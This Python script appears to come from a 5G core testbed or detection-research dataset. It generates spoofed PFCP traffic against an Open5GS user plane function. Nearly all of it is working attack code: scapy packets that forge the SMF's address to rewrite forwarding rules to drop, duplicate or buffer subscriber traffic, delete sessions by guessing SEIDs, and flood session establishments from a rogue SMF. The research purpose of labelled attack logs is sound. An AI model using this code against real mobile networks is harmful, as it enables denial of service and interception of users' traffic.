"""SigLedger attack campaign against one operator (runs inside the att container, PFCP part).

Threat model: an adversary with a foothold on the N4 transport segment (compromised host / misconfigured
VLAN) that can send UDP packets to the UPF with the SMF's source address. PFCP has no message authentication,
so the UPF accepts any well-formed request whose source is an associated peer. Open5GS allocates UP F-SEIDs
from a small pool, so the adversary guesses SEIDs in 1..64.

Episodes (each logged as "<t_start> <t_end> <type> <detail>" in /data/attacks.log):
  mod_drop   one Session Modification Request: Update FAR -> Apply Action DROP (traffic black-holed)
  mod_dupl   one Session Modification Request: Update FAR -> Apply Action FORW|DUPL (traffic duplication)
  mod_buff   one Session Modification Request: Update FAR -> Apply Action BUFF|NOCP (fake idle, stalls downlink)
  del        one Session Deletion Request (session torn down)
  est_flood  rogue SMF (own address) sets up a PFCP association, then floods Session Establishment Requests
usage: python3 attack.py <k> <type> [count] [seed]
"""
import random
import sys
import time

from scapy.all import IP, UDP, send, conf
from scapy.contrib.pfcp import (PFCP, IE_ApplyAction, IE_CreateFAR, IE_CreatePDR, IE_FAR_Id, IE_FSEID,
                                IE_NodeId, IE_PDI, IE_PDR_Id, IE_Precedence, IE_RecoveryTimeStamp,
                                IE_SourceInterface, IE_UpdateFAR, PFCPAssociationSetupRequest,
                                PFCPSessionDeletionRequest, PFCPSessionEstablishmentRequest,
                                PFCPSessionModificationRequest)

conf.verb = 0
K = int(sys.argv[1])
TYPE = sys.argv[2]
COUNT = int(sys.argv[3]) if len(sys.argv) > 3 else 1
rng = random.Random(int(sys.argv[4]) if len(sys.argv) > 4 else 0)
SMF, UPF, ME = "10.10.%d.10" % K, "10.10.%d.11" % K, "10.10.%d.66" % K
log = open("/data/attacks.log", "a")


def pfcp(src, seid, msg):
    return IP(src=src, dst=UPF) / UDP(sport=8805, dport=8805) / PFCP(version=1, S=1, seid=seid,
                                                                       seq=rng.randint(1, 0xFFFFFF)) / msg


def apply(kind):
    if kind == "mod_drop":
        return IE_ApplyAction(DROP=1)
    if kind == "mod_dupl":
        return IE_ApplyAction(FORW=1, DUPL=1)
    return IE_ApplyAction(BUFF=1, NOCP=1)


t0 = time.time()
if TYPE in ("mod_drop", "mod_dupl", "mod_buff"):
    for _ in range(COUNT):
        seid = rng.randint(1, 64)
        far = rng.choice([1, 2])
        send(pfcp(SMF, seid, PFCPSessionModificationRequest(IE_list=[
            IE_UpdateFAR(IE_list=[IE_FAR_Id(id=far), apply(TYPE)])])))
        detail = "seid=%d far=%d" % (seid, far)
        if COUNT > 1:
            time.sleep(rng.uniform(0.5, 2.0))
elif TYPE == "del":
    for _ in range(COUNT):
        seid = rng.randint(1, 64)
        send(pfcp(SMF, seid, PFCPSessionDeletionRequest()))
        detail = "seid=%d" % seid
        if COUNT > 1:
            time.sleep(rng.uniform(0.5, 2.0))
elif TYPE == "est_flood":
    hdr = IP(src=ME, dst=UPF) / UDP(sport=8805, dport=8805)
    send(hdr / PFCP(version=1, S=0, seq=rng.randint(1, 0xFFFFFF)) / PFCPAssociationSetupRequest(IE_list=[
        IE_NodeId(id_type=0, ipv4=ME), IE_RecoveryTimeStamp(timestamp=int(time.time()) + 2208988800)]))
    time.sleep(0.5)
    pkts = []
    for i in range(COUNT):
        cp_seid = rng.getrandbits(32)
        pkts.append(hdr / PFCP(version=1, S=1, seid=0, seq=rng.randint(1, 0xFFFFFF)) / PFCPSessionEstablishmentRequest(
            IE_list=[IE_NodeId(id_type=0, ipv4=ME), IE_FSEID(v4=1, seid=cp_seid, ipv4=ME),
                     IE_CreatePDR(IE_list=[IE_PDR_Id(id=1), IE_Precedence(precedence=255),
                                           IE_PDI(IE_list=[IE_SourceInterface(interface=1)]), IE_FAR_Id(id=1)]),
                     IE_CreateFAR(IE_list=[IE_FAR_Id(id=1), IE_ApplyAction(DROP=1)])]))
    send(pkts, inter=0.02)  # one socket for the whole flood (per-packet send() is too slow)
    detail = "n=%d" % COUNT
else:
    raise SystemExit("unknown type " + TYPE)
log.write("%.6f %.6f %s %s\n" % (t0, time.time(), TYPE, detail))
log.flush()
print(TYPE, detail)
